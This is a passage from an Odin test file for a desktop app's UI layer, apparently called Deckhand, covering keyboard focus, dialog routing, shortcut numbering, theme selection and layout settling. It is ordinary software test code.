			testing.expectf(t, state.layout.left_tab == tab && !state.layout.left_open, "%v: the hidden navigator stays hidden", tab)
		}
		testing.expect(t, core.run_command(core.Set_Left_Tab{tab = .Jobs}, {kind = .UI}).ok)
		testing.expect(t, state.layout.left_open, "View › Jobs: shown")
	}
	testing.expect(t, proof_activate(&b, proof_id(tree, "mode:tools")), "the Tools mode tab")
	testing.expect(t, slice.contains(proof_opened[:], "left_tab:Tools:keep"), "Tools also switches the root canvas")
	// the menus' checkmarks say the left tab, the navigator open or not
	saved := state.layout
	defer state.layout = saved
	state.layout.left_open, state.layout.left_tab = false, .Jobs
	testing.expect(t, left_tab_shown(.Jobs) && !left_tab_shown(.Sessions), "View › Jobs checked with the navigator hidden")
}

// R1 (UX P1): under a blocking Lua dialog with nothing focused in it (a dialog with no field, a
// toggle clicked), Tab goes into the dialog; with no dialog, Tab stays the terminal's.
@(test)
w14_r1_tab_into_modal :: proc(t: ^testing.T) {
	if !proof_setup(t) do return
	dir := proof_data_dir("w14r1tab")
	defer proof_rm(dir)
	s := proof_state()
	b: UI_Host_Bridge
	defer ui_bridge_destroy(&b)
	if !proof_open(t, &b, &s, dir) do return
	ui_bridge_live = &b
	defer ui_bridge_live = nil
	old_focus := state.focus_widget
	defer state.focus_widget = old_focus
	state.focus_widget = ""
	testing.expect(t, !proof_ev(.KEY_DOWN, .TAB), "no dialog: Tab is the terminal's")
	into := 0
	for w in ([]string{"usage", "notifications", "fleet", "palette", "settings"}) {
		state.focus_widget = w
		proof_focus(t, &b, &s, w)
		ui_tree_focus(&b.tree_state, 0)
		testing.expectf(t, b.tree_state.top_modal != 0, "%s: a blocking dialog", w)
		testing.expectf(t, ui_bridge_keys_contained(), "%s: the keys stay out of the panes", w)
		if len(surface_registry.focus_order) == 0 {
			testing.expectf(t, !proof_ev(.KEY_DOWN, .TAB), "%s: nothing to focus: Tab stays out (main.odin contains it)", w)
			continue
		}
		into += 1
		testing.expectf(t, proof_ev(.KEY_DOWN, .TAB), "%s: Tab goes into the dialog", w)
		it, ok := b.tree_state.items[b.tree_state.focused]
		testing.expectf(t, ok && it.modal == b.tree_state.top_modal, "%s: focus is in the dialog", w)
	}
	testing.expect(t, into >= 2, "sometimes: Tab went into a dialog")
	state.focus_widget = ""
	testing.expect(t, !ui_bridge_keys_contained(), "no dialog: the keys are the pane's")
}

@(private = "file")
DRAFT_LUA :: `return ui.component{id = "user.draft", slot = "workspace.inspector", order = 30,
	render = function(p, st)
		return ui.column{key = "draft_box", ui.field{key = "draft", value = "", placeholder = "Reply"}}
	end}
`

// R1 (UX P1): only the native surface bars' fields are native (surface_focused_field's names);
// The keyboard and numbered Window actions follow the actual Bridge rows, not
// the core's current-session-first ordering, including after folding Pinned.
@(test)
bridge_row_keys :: proc(t: ^testing.T) {
	if !proof_setup(t) do return
	dir := proof_data_dir("bridgekeys")
	defer proof_rm(dir)
	s := proof_state()
	s.open_sessions[1].pi_session_id = "pinned"
	s.open_sessions[1].tabs[0].pane = 1
	s.open_sessions[1].tabs[1].pane = 2
	s.open_sessions[1].tabs[2].pane = 1
	s.sidebar.pinned_sessions = make([dynamic]string, context.temp_allocator)
	append(&s.sidebar.pinned_sessions, "pinned")
	b: UI_Host_Bridge
	defer ui_bridge_destroy(&b)
	if !proof_open(t, &b, &s, dir) do return
	ui_bridge_live = &b
	defer ui_bridge_live = nil
	old := state.open_sessions
	state.open_sessions = s.open_sessions
	defer state.open_sessions = old
	tr := ui_bridge_tree(&b)
	for slot, i in ([]u8{9, 0, 10}) {
		tab := proof_find(tr, fmt.tprintf("tab:%d", i+7), proof_find(tr, "strip"))
		testing.expect_value(t, tr.nodes[tab].focus.shortcut, slot)
	}
	for i in 1 ..= 9 {
		code := sapp.Keycode(int(sapp.Keycode._0) + i)
		testing.expect(t, !ui_bridge_live_event(&sapp.Event{type = .KEY_DOWN, key_code = code, modifiers = sapp.MODIFIER_SUPER}), "native digit stays with menu")
		testing.expect_value(t, menubar_key_action(code, sapp.MODIFIER_SUPER), fmt.tprintf("tab_%d", i))
	}
	testing.expect_value(t, proof_ran("focus_tab"), 0)
	for i in 1 ..= 6 {
		code := sapp.Keycode(int(sapp.Keycode._0) + i)
		mods := u32(sapp.MODIFIER_SUPER | sapp.MODIFIER_ALT)
		testing.expect(t, !ui_bridge_live_event(&sapp.Event{type = .KEY_DOWN, key_code = code, modifiers = mods}), "native option digit stays with menu")
		testing.expect_value(t, menubar_key_action(code, mods), fmt.tprintf("session_%d", i))
	}
	testing.expect_value(t, proof_ran("focus_session"), 0)
	side := proof_find(tr, "deckhand.sidebar")
	ui_tree_focus(&b.tree_state, proof_id(tr, "filter", side))
	for id, i in ([]u64{5, 4}) {
		cmd, ok := session_nth(i)
		focus, is_focus := cmd.(core.Focus_Session)
		testing.expect(t, ok && is_focus && focus.session == id, "shortcut follows visible order")
		row := proof_find(tr, fmt.tprintf("session:%d", id), side)
		testing.expect_value(t, tr.nodes[row].focus.shortcut, u8(18+i))
		testing.expect(t, proof_ev(.KEY_DOWN, .DOWN))
		testing.expect_value(t, b.tree_state.focused, proof_id(tr, fmt.tprintf("session:%d", id), side))
	}
	testing.expect(t, proof_ev(.KEY_DOWN, .UP))
	testing.expect_value(t, b.tree_state.focused, proof_id(tr, "session:5", side))
	testing.expect(t, proof_ev(.KEY_DOWN, .SPACE))
	proof_frame(t, &b, "peek")
	if !testing.expect(t, proof_find(ui_bridge_tree(&b), "peek_dialog") != 0, "Space peeks without opening") do return
	proof_ev(.KEY_DOWN, .ESCAPE)
	proof_frame(t, &b, "peek closed")
	tr = ui_bridge_tree(&b)
	proof_activate(&b, proof_id(tr, "fold", proof_find(tr, "pinned", proof_find(tr, "deckhand.sidebar"))))
	proof_frame(t, &b, "folded")
	cmd, ok := session_nth(0)
	focus, is_focus := cmd.(core.Focus_Session)
	testing.expect(t, ok && is_focus && focus.session == 4)
	_, second := session_nth(1)
	testing.expect(t, !second, "folded row has no shortcut")
	ui_bridge_focus_key(&b, "deckhand.sidebar", "filter")
	proof_ev(.KEY_DOWN, .DOWN)
	proof_ev(.KEY_DOWN, .ENTER)
	testing.expect(t, slice.contains(proof_runs[:], "focus_session"), "Enter opens")
	// Reorder by name and give all six shortcuts a destination.
	for id in u64(6) ..= 10 do append(&s.open_sessions, core.Open_Session{id = id, project_id = 1, title = fmt.tprintf("Build %d", 10-id)})
	s.sidebar.sort[.Sessions] = .Name
	state.open_sessions = s.open_sessions
	proof_focus(t, &b, &s, "")
	for id, i in ([]u64{10, 9, 8, 7, 6, 4}) {
		target, enabled := session_nth(i)
		row, valid := target.(core.Focus_Session)
		testing.expectf(t, enabled && valid && row.session == id, "⌥⌘%d names the visible session %d", i + 1, id)
	}
	// No visible list: the Window menu and shortcuts must still have all
	// their targets, even when the collapsed section keeps a waiting row.
	s.open_sessions[0].tabs[0].waiting = true
	// A chip left on behind the collapsed section (or the hidden rail) isn't visible, so it
	// doesn't narrow the shortcuts: they number every open session.
	state.sidebar.only_waiting = true
	defer state.sidebar.only_waiting = false
	for hidden in ([]bool{false, true}) {
		if hidden do s.layout.left_open = false
		else {
			tr = ui_bridge_tree(&b)
			testing.expect(t, proof_activate(&b, proof_id(tr, "collapse", proof_find(tr, "deckhand.sidebar"))))
		}
		proof_focus(t, &b, &s, "")
		rows := core.sidebar_open_all()
		testing.expect(t, len(rows) >= 6 && len(core.sidebar_open()) < len(rows), "the fixture's chip narrows the visible list")
		for i in 0 ..< 6 {
			target, enabled := session_nth(i)
			row, valid := target.(core.Focus_Session)
			testing.expectf(t, enabled && valid && row.session == rows[i].id, "rail hidden=%v, shortcut %d", hidden, i+1)
			testing.expect_value(t, session_nth_title(i), core.open_session_title(rows[i]))
		}
	}
}

// ⌥⇧⌘F focuses the Bridge's session filter (a tree field: it takes the keys), Esc clears it and
// gives the keyboard back. R2: Esc in any other field outside a dialog (a reply's draft) only gives
// the keyboard back: its text stays.
@(test)
w14_r1_filter_focus :: proc(t: ^testing.T) {
	if !proof_setup(t) do return
	dir := proof_data_dir("w14r1filter", {"components/draft.lua", DRAFT_LUA})
	defer proof_rm(dir)
	s := proof_state()
	b: UI_Host_Bridge
	defer ui_bridge_destroy(&b)
	if !proof_open(t, &b, &s, dir) do return
	ui_bridge_live = &b
	defer ui_bridge_live = nil
	old_focus := state.focus_widget
	defer state.focus_widget = old_focus
	for w in ([]string{"browser_url", "browser_find", "browser_prompt", "term_find", "comment_new", "editor_find", "editor_replace", "editor_goto"}) {
		state.focus_widget = w
		testing.expectf(t, native_widget_focused(), "%s is a native field", w)
	}
	for w in core.FOCUS_WIDGETS {
		state.focus_widget = w
		_, _, box := surface_focused_field()
		if native_widget_focused() do testing.expectf(t, box != {} || strings.has_prefix(w, "editor_") || w == "term_find", "%s: native only where surface_focused_field serves it", w)
	}
	for w in ([]string{"sidebar_filter", "setup", "rename_project", "files", "job_sheet", "settings_page", "project_search", "palette"}) {
		state.focus_widget = w
		testing.expectf(t, !native_widget_focused(), "%s is no native field", w)
	}
	state.focus_widget = ""
	a := action_by_id("filter")
	if !testing.expect(t, a != nil && a.ui != nil && action_ok("filter"), "⌥⇧⌘F applies and focuses in the window") do return
	// R2: with the sidebar collapsed the request finds no field: it expires, and Show clicked later
	// gives the filter no keyboard
	sidebar := proof_find(ui_bridge_tree(&b), "deckhand.sidebar")
	collapse := proof_id(ui_bridge_tree(&b), "collapse", sidebar)
	if !testing.expect(t, collapse != 0 && proof_activate(&b, collapse), "the sidebar's Hide") do return
	ui_tree_focus(&b.tree_state, 0)
	proof_frame(t, &b, "sidebar collapsed")
	testing.expect(t, proof_id(ui_bridge_tree(&b), "filter", proof_find(ui_bridge_tree(&b), "deckhand.sidebar")) == 0, "collapsed: no filter")
	ui_bridge_focus_want("deckhand.sidebar", "filter")
	for _ in 0 ..< UI_BRIDGE_FOCUS_LAYOUTS {
		proof_frame(t, &b, "collapsed layout")
		ui_bridge_focus_try(&b)
	}
	testing.expect(t, ui_bridge_focus_req.key == "" && b.tree_state.focused == 0, "the request expired, nothing focused")
	if !testing.expect(t, proof_activate(&b, proof_id(ui_bridge_tree(&b), "collapse", proof_find(ui_bridge_tree(&b), "deckhand.sidebar"))), "Show") do return
	ui_tree_focus(&b.tree_state, 0)
	proof_frame(t, &b, "sidebar shown")
	proof_frame(t, &b, "sidebar shown settled")
	ui_bridge_focus_try(&b)
	testing.expect(t, !ui_bridge_field_focused(), "Show: the filter does not take the keyboard")
	// shown: ⌥⇧⌘F's request is met at the next layout
	ui_bridge_focus_want("deckhand.sidebar", "filter")
	ui_bridge_focus_try(&b)
	testing.expect(t, ui_bridge_focus_req.key == "" && ui_bridge_field_focused(), "the sidebar's filter takes the keyboard")
	filter := b.tree_state.focused
	testing.expect(t, ui_bridge_field_focused(), "a tree field")
	testing.expect(t, proof_ev(.CHAR, ch = 'x') && proof_ev(.CHAR, ch = 'y'), "typed into the filter")
	text, _, _ := ui_tree_field(&b.tree_state, filter)
	testing.expect_value(t, text, "xy")
	testing.expect(t, proof_ev(.KEY_DOWN, .ESCAPE), "Esc is the filter's")
	testing.expect_value(t, b.tree_state.focused, 0)
	text, _, _ = ui_tree_field(&b.tree_state, filter)
	testing.expect_value(t, text, "")
	testing.expect(t, !ui_bridge_field_focused() && state.focus_widget == "", "the keyboard is the pane's again")
	// a draft: Esc leaves it, its text kept
	draft := proof_id(ui_bridge_tree(&b), "draft")
	if !testing.expect(t, draft != 0, "the draft field") do return
	ui_tree_focus(&b.tree_state, draft)
	testing.expect(t, proof_ev(.CHAR, ch = 'h') && proof_ev(.CHAR, ch = 'i'), "typed into the draft")
	testing.expect(t, proof_ev(.KEY_DOWN, .ESCAPE), "Esc is the draft's")
	testing.expect_value(t, b.tree_state.focused, 0)
	text, _, _ = ui_tree_field(&b.tree_state, draft)
	testing.expect_value(t, text, "hi")
	testing.expect(t, !uit_clears_on_escape("draft") && !uit_clears_on_escape("prompt") && !uit_clears_on_escape("text") && uit_clears_on_escape("filter") && uit_clears_on_escape("x:filter"), "only filters and searches clear")
}

// R1 (UX P2): ⌘/ and the palette's Shortcuts (focus "shortcuts") open Settings on its Keyboard
// section; View › Fleet, Edit UI… and New Dry Dock… open their dialogs; ⇧⌘\ goes back from the
// Deck to the session it took off screen; an Atlas action opens Atlas's page on its section, until
// the user picks another.
@(test)
w14_r1_routes :: proc(t: ^testing.T) {
	if !proof_setup(t) do return
	dir := proof_data_dir("w14r1routes")
	defer proof_rm(dir)
	s := proof_state()
	b: UI_Host_Bridge
	defer ui_bridge_destroy(&b)
	if !proof_open(t, &b, &s, dir) do return
	tree := proof_focus(t, &b, &s, "settings")
	testing.expect(t, proof_find(tree, "settings") != 0 && proof_find(tree, "setting:shortcuts") == 0, "ordinary Settings does not force Keyboard")
	tree = proof_focus(t, &b, &s, "shortcuts")
	testing.expect(t, proof_find(tree, "setting:shortcuts") != 0, "Shortcuts: Settings on its Keyboard section, never a blank screen")
	for menu in menubar_items() {
		keys := menubar_keys(menu)
		if keys == "" do continue
		found := false
		for n in tree.nodes do if uiir.str_get(tree, n.text) == keys {found = true; break}
		testing.expectf(t, found, "%s in Keyboard & Menus", keys)
	}
	for x in SHORTCUTS_EXTRA {
		found := false
		for n in tree.nodes do if uiir.str_get(tree, n.text) == x.label {
			key := proof_find(tree, "keys", n.parent)
			found = key != 0 && uiir.str_get(tree, tree.nodes[key].text) == x.keys
			break
		}
		testing.expectf(t, found, "shortcut %s: %s", x.label, x.keys)
	}
	// a section picked: Settings as usual again (its focus back to settings)
	testing.expect(t, proof_activate(&b, proof_id(tree, "section:appearance")), "Appearance picked")
	testing.expect_value(t, proof_ran("set_focus"), 1)
	for c in ([][2]string{{"show_fleet", "fleet"}, {"edit_ui", "edit_ui"}, {"new_dry_dock", "dry_dock"}}) {
		a := action_by_id(c[0])
		if !testing.expectf(t, a != nil, "%s is an action", c[0]) do continue
		cmd, ok := a.make()
		f, is := cmd.(core.Set_Focus)
		testing.expectf(t, ok && is && f.widget == c[1], "%s opens %s", c[0], c[1])
		testing.expectf(t, core.is_widget(c[1]), "%s is a focus", c[1])
		tree = proof_focus(t, &b, &s, c[1])
		testing.expectf(t, proof_find(tree, fmt.tprintf("overlay:%s", c[1])) != 0, "%s: its dialog shows", c[1])
		found := false
		for it in menubar_items() do if it.action == c[0] do found = true
		testing.expectf(t, found, "%s has a menu row", c[0])
	}
	// ⇧⌘\: the Deck, and back
	{
		saved_open, saved_cur, saved_before := state.open_sessions, state.current_session, state.shown_before
		defer state.open_sessions, state.current_session, state.shown_before = saved_open, saved_cur, saved_before
		state.open_sessions = s.open_sessions
		state.current_session, state.shown_before = 0, 5
		cmd, ok := action_by_id("deck_view").make()
		fs, is := cmd.(core.Focus_Session)
		testing.expect(t, ok && is && fs.session == 5, "from the Deck: back to the session it took off screen")
		state.shown_before = 0
		cmd, ok = action_by_id("deck_view").make()
		fs, is = cmd.(core.Focus_Session)
		testing.expect(t, ok && is && fs.session != 0, "else an open session")
		state.current_session = 5
		pt := core.right_panels_tab(core.cur())
		if testing.expect(t, pt != nil) {
			pt.action_items = make([dynamic]core.Action_Item, context.temp_allocator)
			append(&pt.action_items, core.Action_Item{id = "q", status = .Answered_Pending})
			_, enabled := action_by_id("answer_action_item").make()
			testing.expect(t, !enabled, "queued is not open")
			pt.action_items[0].status = .Open
			_, enabled = action_by_id("answer_action_item").make()
			testing.expect(t, enabled, "open question enables palette action")
			pt.action_items = nil
		}
		cmd, ok = action_by_id("deck_view").make()
		_, is_deck := cmd.(core.Show_No_Session)
		testing.expect(t, ok && is_deck, "from a session: the Deck")
	}
	for id in ([]string{"atlas_inbox_approve", "atlas_inbox_dismiss", "atlas_inbox_dismiss_once", "answer_action_item"}) {
		testing.expectf(t, action_by_id(id) != nil, "palette: %s", id)
	}
	// The same reviewed card powers all three key and palette bindings. No
	// proposal is touched: proof_run records the command, never applies it.
	old_focus, old_live := state.focus_widget, ui_bridge_live
	defer state.focus_widget, ui_bridge_live = old_focus, old_live
	state.focus_widget, ui_bridge_live = "atlas", &b
	clear(&s.pending_confirmations)
	// Atlas's sections
	saved_want, saved_gen := ui_bridge_atlas_want, ui_bridge_window_gen
	defer ui_bridge_atlas_want, ui_bridge_window_gen = saved_want, saved_gen
	tree = proof_focus(t, &b, &s, "atlas")
	testing.expect(t, proof_find(tree, "inbox", proof_find(tree, "deckhand.atlas")) == 0, "Atlas opens on Chat")
	for id in ([]string{"atlas_tab_inbox", "atlas_tab_memory", "atlas_tab_history_safety", "atlas_tab_mods", "atlas_tab_chat"}) {
		testing.expectf(t, action_by_id(id) != nil && action_by_id(id).ui != nil, "%s", id)
	}
	ui_bridge_atlas_want = {"inbox", ui_bridge_atlas_want.serial + 1}
	ui_bridge_window_gen += 1
	cp := core.Ui_Control_Plane{}
	cp.atlas.proposals.proposals = []core.Atlas_Wire_Proposal{{id = "one", kind = "customization", summary = "First"}, {id = "two", kind = "customization", summary = "Second"}}
	ui_bridge_sync_views(&b, &s, &cp)
	proof_frame(t, &b, "atlas inbox")
	tree = ui_bridge_tree(&b)
	testing.expect(t, proof_find(tree, "inbox", proof_find(tree, "deckhand.atlas")) != 0, "atlas_tab_inbox: Atlas on its Inbox")
	testing.expect(t, !proof_ev(.KEY_DOWN, .A), "cannot approve before Review change")
	testing.expect(t, proof_activate(&b, proof_id(tree, "preview", proof_find(tree, "card:two"))), "Review the second card")
	proof_frame(t, &b, "review")
	proof_frame(t, &b, "review settled")
	// The Bridge filter and the input method own letters even with an expanded card.
	filter := proof_id(ui_bridge_tree(&b), "filter", proof_find(ui_bridge_tree(&b), "deckhand.sidebar"))
	ui_tree_focus(&b.tree_state, filter)
	testing.expect(t, ui_bridge_field_focused(), "filter has focus")
	for key in ([]sapp.Keycode{.A, .D, .X}) do proof_ev(.KEY_DOWN, key)
	ui_tree_ime(&b.tree_state, "ご", 3)
	testing.expect(t, len(b.tree_state.marked) > 0)
	b.tree_state.focused = 0
	for key in ([]sapp.Keycode{.A, .D, .X}) do proof_ev(.KEY_DOWN, key)
	ui_tree_ime(&b.tree_state, "")
	testing.expect_value(t, proof_ran("proposal_approve") + proof_ran("proposal_dismiss"), 0)
	for key in ([]sapp.Keycode{.A, .D, .X}) do testing.expectf(t, proof_ev(.KEY_DOWN, key), "triage %v", key)
	testing.expect_value(t, proof_ran("proposal_approve"), 1)
	testing.expect_value(t, proof_ran("proposal_dismiss"), 2)
	shift_d := sapp.Event{type = .KEY_DOWN, key_code = .D, modifiers = sapp.MODIFIER_SHIFT}
	testing.expect(t, ui_bridge_live_event(&shift_d) && proof_ran("proposal_dismiss") == 3, "Shift+D is Not now")
	proof_focus(t, &b, &s, "palette")
	for id, i in ([]string{"atlas_inbox_approve", "atlas_inbox_dismiss", "atlas_inbox_dismiss_once"}) {
		cmd, ok := action_by_id(id).make()
		if i == 0 {
			c, yes := cmd.(core.Proposal_Approve)
			testing.expect(t, ok && yes && c.id == "two", "Approve the reviewed card")
		} else {
			c, yes := cmd.(core.Proposal_Dismiss)
			testing.expect(t, ok && yes && c.id == "two" && c.remember == (i == 1), "Dismiss vs Not now")
		}
	}
	tree = proof_focus(t, &b, &s, "atlas")
	testing.expect(t, proof_activate(&b, proof_id(tree, "section:memory")), "Memory picked")
	proof_frame(t, &b, "atlas memory")
	tree = ui_bridge_tree(&b)
	atlas := proof_find(tree, "deckhand.atlas")
	testing.expect(t, atlas != 0 && proof_find(tree, "memory", atlas) != 0 && proof_find(tree, "inbox", atlas) == 0, "the user's pick wins over the request")
}

// R1 (UX P2): a pane whose tab is not on screen (Atlas's page stands in for the panes) has no
// rects: no press falls through to a terminal the user cannot see.
@(test)
w14_r1_hidden_pane_rects_cleared :: proc(t: ^testing.T) {
	if !proof_setup(t) do return
	s := proof_state()
	saved_open, saved_cur := state.open_sessions, state.current_session
	defer state.open_sessions, state.current_session = saved_open, saved_cur
	state.open_sessions, state.current_session = s.open_sessions, 5
	cs := core.cur()
	if !testing.expect(t, cs != nil && len(cs.panes) == 2, "the session's two panes") do return
	for &p in cs.panes do p.frame, p.rect = {10, 10, 300, 200}, {10, 30, 300, 180}
	b: UI_Host_Bridge
	old := ui_bridge_live
	ui_bridge_live = &b
	defer ui_bridge_live = old
	surface_registry_begin(proof_frame_no + 1) // no surface placed: the panes' tabs are not on screen
	ui_bridge_live_panes()
	for &p in cs.panes {
		testing.expectf(t, p.frame == {} && p.rect == {}, "pane %d: no rect while hidden (%v %v)", p.id, p.frame, p.rect)
		testing.expectf(t, !pane_shown(&p), "pane %d: not on screen: no press, move or wheel reaches its tab (main.odin's hidden)", p.id)
	}
	// A mirrored terminal has no local session, but must still follow its surface on resize.
	cs.machine = 2
	p := &cs.panes[0]
	defer surface_forget(p.active)
	for width, i in ([]f32{600, 400}) {
		surface_registry_begin(proof_frame_no + 2 + u64(i))
		surface_node_rect(1, {0, 0, width, 300})
		surface_place(p.active, .Terminal, 1, p.id, .Surfaces, true)
		surface_registry_commit({})
		ui_bridge_live_panes()
		testing.expect_value(t, p.frame.z, width)
	}
}

// R2 (UX P2): the window's Lua chrome is in the user's look and appearance (Settings › Look,
// View › Look), as the headless host's is (ui_supervisor_look): each of the four looks, dark and
// light, resolves to its own theme; Study 06 is a look the user can pick (look_study06) and the
// one marked current when it is.
@(test)
w14_r2_window_follows_the_look :: proc(t: ^testing.T) {
	if !proof_setup(t) do return
	dir := proof_data_dir("w14r2look")
	defer proof_rm(dir)
	s := proof_state()
	b: UI_Host_Bridge
	defer ui_bridge_destroy(&b)
	if !proof_open(t, &b, &s, dir) do return
	for look in core.Theme_Id do for appearance in ([]core.Appearance{.Dark, .Light}) {
		s.settings.theme, s.settings.appearance = look, appearance
		s.version += 1
		ui_bridge_sync_views(&b, &s)
		proof_frame(t, &b, "look")
		want := fmt.tprintf("deckhand.%s", core.enum_wire_name(look))
		testing.expectf(t, b.host.look == want && b.host.light == (appearance == .Light), "%v %v: the host's look %s light=%v", look, appearance, b.host.look, b.host.light)
		testing.expectf(t, b.host.cur != nil && b.host.cur.look == want, "%v %v: the theme resolved (%v)", look, appearance, b.host.diags[:])
	}
	a := action_by_id("look_study06")
	if testing.expect(t, a != nil, "look_study06") {
		cmd, ok := a.make()
		th, is := cmd.(core.Set_Theme)
		testing.expect(t, ok && is && th.name == .Study06, "Study 06 can be picked")
	}
	tree := proof_focus(t, &b, &s, "settings")
	if testing.expect(t, proof_activate(&b, proof_id(tree, "section:appearance")), "Appearance") {
		proof_frame(t, &b, "appearance")
		tree = ui_bridge_tree(&b)
		// The looks are a dropdown's options: open it first.
		if testing.expect(t, proof_activate(&b, proof_id(tree, "trigger", proof_find(tree, "control:look"))), "the Look menu") {
			proof_frame(t, &b, "looks")
			tree = ui_bridge_tree(&b)
		}
		st := proof_id(tree, "look:study06")
		testing.expect(t, st != 0, "the Study 06 look button")
		if i := proof_find(tree, "look:study06"); i != 0 do testing.expect(t, .Disabled not_in tree.nodes[i].flags, "Study 06: selectable")
	}
}

// Settings closes on one Esc after a pick from one of its dropdowns: the pick closes the menu,
// the keyboard goes back to the dropdown's button, and Esc there is the dialog's.
@(test)
settings_dropdown_pick_then_escape_closes :: proc(t: ^testing.T) {
	if !proof_setup(t) do return
	dir := proof_data_dir("dropesc")
	defer proof_rm(dir)
	s := proof_state()
	clear(&s.pending_confirmations) // its approval sheet would sit above Settings
	b: UI_Host_Bridge
	defer ui_bridge_destroy(&b)
	if !proof_open(t, &b, &s, dir) do return
	tree := proof_focus(t, &b, &s, "settings")
	if !testing.expect(t, proof_activate(&b, proof_id(tree, "section:appearance")), "Appearance") do return
	proof_frame(t, &b, "appearance")
	tree = ui_bridge_tree(&b)
	trigger := proof_id(tree, "trigger", proof_find(tree, "control:look"))
	if !testing.expect(t, proof_click(&b, trigger), "the Look menu opens") do return
	proof_frame(t, &b, "looks")
	tree = ui_bridge_tree(&b)
	if !testing.expect(t, proof_click(&b, proof_id(tree, "look:study06")), "Study 06 is picked") do return
	proof_frame(t, &b, "picked")
	proof_frame(t, &b, "picked")
	tree = ui_bridge_tree(&b)
	testing.expect(t, proof_ran("set_theme") == 1, "the pick ran")
	testing.expect(t, proof_find(tree, "look:study06") == 0, "the pick closed the menu")
	testing.expect_value(t, b.tree_state.focused, trigger) // the keyboard is back on the Look button
	before := proof_ran("set_focus")
	testing.expect(t, ui_bridge_key(&b, &sapp.Event{type = .KEY_DOWN, key_code = .ESCAPE}), "Esc is the dialog's")
	proof_frame(t, &b, "escape")
	testing.expect_value(t, proof_ran("set_focus"), before + 1) // close_settings: set_focus{widget = ""}
}

// IDE → Welcome used the old IDE controls' widths: the subtitle took 15
// lines and both rows stacked four high until the next input event.
@(test)
bundled_welcome_and_views_first_frame :: proc(t: ^testing.T) {
	if !proof_setup(t) do return
	s := proof_state()
	clear(&s.pending_confirmations)
	sessions := s.open_sessions
	b: UI_Host_Bridge
	defer ui_bridge_destroy(&b)
	if !proof_open(t, &b, &s, "") do return
	for v, i in ([]struct {key, focus: string, tab: core.Left_Tab}{
		{"welcome", "", .Sessions}, {"deck", "", .Sessions}, {"library", "picker:projects", .Sessions},
		{"chats", "picker:chats", .Sessions}, {"settings", "settings", .Sessions}, {"jobs", "", .Jobs},
		{"tools", "", .Tools}, {"yard", "", .Docks}, {"ide", "", .Files}, {"welcome", "", .Sessions},
	}) {
		s.layout.left_open, s.layout.right_open = i != 0, i != 0
		s.current_session, s.open_sessions = 5, sessions
		if v.key == "welcome" || v.key == "deck" do s.current_session = 0
		if v.key == "welcome" do s.open_sessions = nil
		s.layout.left_tab, s.focus_widget = v.tab, v.focus
		s.version += 1
		ui_bridge_sync_views(&b, &s)
		for width in ([]f32{PROOF_W, 420, PROOF_W}) {
			proof_frame(t, &b, v.key, width = width)
			tr := ui_bridge_tree(&b)
			testing.expectf(t, proof_find(tr, v.key) != 0, "%s mounted", v.key)
			first := uitt_wrap_layout(&b.tree_state, popup_only = false)
			if v.key == "welcome" && width == PROOF_W {
				card := proof_find(tr, "content", proof_find(tr, "welcome"))
				sub, shown := proof_box(&b, proof_id(tr, "subtitle", card))
				testing.expectf(t, card != 0 && shown, "Welcome subtitle: %v", sub)
				testing.expectf(t, strings.contains(first, "actions: new\n") && proof_find(tr, "other", card) == 0, "Welcome has one action row: %s", first)
			}
			testing.expectf(t, !b.tree_state.reflow, "%s %v settled before present", v.key, width)
			retries := b.counters.wrap_retries
			for _ in 0 ..< 2 {
				proof_frame(t, &b, v.key, width = width)
				last := uitt_wrap_layout(&b.tree_state, popup_only = false)
				testing.expectf(t, first == last, "%s %v: %s -> %s", v.key, width, first, last)
			}
			testing.expect_value(t, b.counters.wrap_retries, retries)
		}
	}
}

// Freeze the view, not the layout. Check the first two transitions too: a
// layout that alternates between two widths is not settled on the third frame.
@(private = "file")
proof_popup :: proc(t: ^testing.T, b: ^UI_Host_Bridge, what: string, loc := #caller_location) {
	proof_frame(t, b, what)
	first := uitt_wrap_layout(&b.tree_state)
	testing.expectf(t, first != "", "%s: popup appeared", what, loc = loc)
	for _ in 0 ..< 2 {
		proof_frame(t, b, what)
		last := uitt_wrap_layout(&b.tree_state)
		testing.expectf(t, first == last, "%s: %q -> %q", what, first, last, loc = loc)
	}
}

// Neither project path may push a session's hit centre outside the library.
@(test)
project_resume_hit :: proc(t: ^testing.T) {
	if !proof_setup(t) do return
	s := proof_state()
	clear(&s.pending_confirmations)
	clear(&s.open_sessions)
	s.current_session = 0
	s.projects[0].cwd = "/Users/test/workspace/projects/deeply/nested/folders/with/very/long/paths/that/must/fit/the/project/list/and/the/selected/project/checkout"
	s.sessions = make([dynamic]core.Session, context.temp_allocator)
	append(&s.sessions, core.Session{id = "c1", title = "C: fast vs steady"})
	s.focus_widget = "picker:projects"
	b: UI_Host_Bridge
	defer ui_bridge_destroy(&b)
	if !proof_open(t, &b, &s, "") do return
	tr := ui_bridge_tree(&b)
	library := proof_find(tr, "library", proof_find(tr, "deckhand.projects"))
	if !testing.expect(t, library != 0) do return
	box, _ := proof_box(&b, tr.nodes[library].id)
	for key in ([]string{"project:1", "pin:1", "resume:c1", "path"}) {
		id := proof_id(tr, key, library)
		r, visible := proof_box(&b, id)
		testing.expectf(t, visible && r.x >= box.x && r.x + r.z <= box.x + box.z, "%s %v inside library %v", key, r, box)
	}
	for label in ([][2]string{{"project:1", "secondary"}, {"detail", "path"}}) {
		parent := proof_find(tr, label[0], library)
		bounds, _ := proof_box(&b, tr.nodes[parent].id)
		text := proof_id(tr, label[1], parent)
		r, ok := proof_box(&b, text)
		shown := b.tree_state.elisions[text].shown
		testing.expectf(t, ok && r.x + r.z <= bounds.x + bounds.z && strings.contains(shown, "…") && strings.has_suffix(shown, "checkout"), "%s: %v in %v: %q", label[1], r, bounds, shown)
	}
	id := proof_id(tr, "resume:c1", library)
	testing.expect(t, proof_click(&b, id) && proof_ran("open_session") == 1, "resume the selected project session at its centre")
}

// A host name with no spaces (a CI runner's) must not widen New chat or New session past their
// dialogs: it shortens, and everything in a dialog stays within its width (Start's centre too).
@(test)
launch_dialogs_long_host :: proc(t: ^testing.T) {
	if !proof_setup(t) do return
	s := proof_state()
	clear(&s.pending_confirmations)
	s.live.machine = "sjc22-bm213-f9479c33-4540-4dd4-be03-b77366c869f8-4EC1A7DD554C"
	append(&s.projects, core.Project{id = 2, group = .Chats, cwd = "/tmp", label = "Chats", name = "Chats"})
	b: UI_Host_Bridge
	defer ui_bridge_destroy(&b)
	if !proof_open(t, &b, &s, "") do return
	elided := 0
	for widget in ([][2]string{{"picker:new_chat", "chat_launch"}, {"picker:new_session", "launch"}}) {
		s.focus_widget = widget[0]
		s.version += 1
		ui_bridge_sync_views(&b, &s)
		proof_popup(t, &b, widget[0])
